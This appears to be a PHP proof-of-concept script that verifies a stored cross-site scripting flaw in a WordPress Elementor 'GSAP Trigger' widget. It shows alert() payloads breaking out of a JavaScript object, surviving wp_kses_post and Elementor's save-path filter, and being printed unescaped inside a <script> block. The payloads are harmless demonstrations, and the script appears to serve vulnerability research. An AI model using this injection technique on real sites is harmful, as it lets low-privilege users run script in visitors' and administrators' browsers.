<?php
/**
 * Direct render test for BW GSAP Trigger widget
 * Simulates what the widget outputs when a contributor's payload is in the data
 */

// 1. Confirm KSES behavior
echo "=== KSES TEST ===\n";
$payload_from = "opacity: 1,\n}); alert('XSS_FROM'); ({";
$payload_to   = "opacity: 0,\n}); alert('XSS_TO'); ({";
$payload_trigger = "trigger: \".bw-eg\",\nstart: \"top bottom\",";

$kses_from = wp_kses_post($payload_from);
$kses_to = wp_kses_post($payload_to);
echo "Original from: $payload_from\n";
echo "KSES from:     $kses_from\n";
echo "Survived: " . ($kses_from === $payload_from ? 'YES' : 'NO') . "\n\n";

// 2. Simulate the widget's render output (lines 978-993 of bw-gsap-trigger.php)
echo "=== RENDER SIMULATION ===\n";
$options = get_option('plugin_options');
$gsap_options = isset($options['gsap_options']) ? $options['gsap_options'] : '';
echo "GSAP option: " . var_export($gsap_options, true) . "\n";

$html_code = '<div class="bw-eg">Test content</div>';
$html_trigger = $kses_from === $payload_from ? $payload_trigger : '[STRIPPED]';
$html_js_from = $kses_from;
$html_js_to = $kses_to;
$shared_class = 'bw-eg';
$script_id = 'rt-test-gsap';

// This is exactly what lines 973-994 of bw-gsap-trigger.php output
ob_start();
echo '<div class="bw-gsap-code-box" id="'. $script_id .'">';
echo $html_code;
echo '</div>';

if ( isset($gsap_options) && !empty($gsap_options) ) {
    echo '<script>
        jQuery(window).ready(function($) {
            gsap.registerPlugin(ScrollTrigger);
            const tl = gsap.timeline({
                scrollTrigger: {
                '. $html_trigger .'
            }});
            tl.from(".'. esc_js( $shared_class ) .'", {
                '. $html_js_from .'
            })
            tl.to(".'. esc_js( $shared_class ) .'", {
                '. $html_js_to .'
            })
        });
    </script>';
}
$output = ob_get_clean();

echo "\n--- RENDERED HTML ---\n";
echo $output;
echo "\n--- END ---\n\n";

// 3. Check for XSS in output
echo "=== VERDICT ===\n";
if (strpos($output, "alert('XSS_FROM')") !== false) {
    echo "[+] XSS PAYLOAD PRESENT in <script> block — STORED XSS CONFIRMED\n";
    echo "[+] Contributor can inject arbitrary JS via GSAP Trigger TEXTAREA fields\n";
    echo "[+] wp_kses_post() does not strip non-HTML content\n";
    echo "[+] Widget outputs TEXTAREA values directly inside <script> without escaping\n";
} else {
    echo "[-] Payload not found in output\n";
}

// 4. Test Elementor's save-path KSES (the actual map_deep + wp_kses_post from document.php:839)
echo "\n=== ELEMENTOR SAVE PATH SIMULATION ===\n";
$elementor_data = array(
    array(
        'id' => 'test',
        'elType' => 'widget',
        'widgetType' => 'b_gsap_trigger',
        'settings' => array(
            'widget_type' => 'html',
            'widget_html_js_tl_from' => $payload_from,
            'widget_html_js_tl_to' => $payload_to,
        ),
    ),
);

// Simulate Elementor's map_deep wp_kses_post (document.php:839-842)
$sanitized = map_deep($elementor_data, function($value) {
    return is_bool($value) || is_null($value) ? $value : wp_kses_post($value);
});

$saved_from = $sanitized[0]['settings']['widget_html_js_tl_from'];
$saved_to = $sanitized[0]['settings']['widget_html_js_tl_to'];
echo "After Elementor save KSES:\n";
echo "  tl_from: $saved_from\n";
echo "  tl_to:   $saved_to\n";
echo "  Payload survived: " . ($saved_from === $payload_from ? 'YES' : 'NO') . "\n";
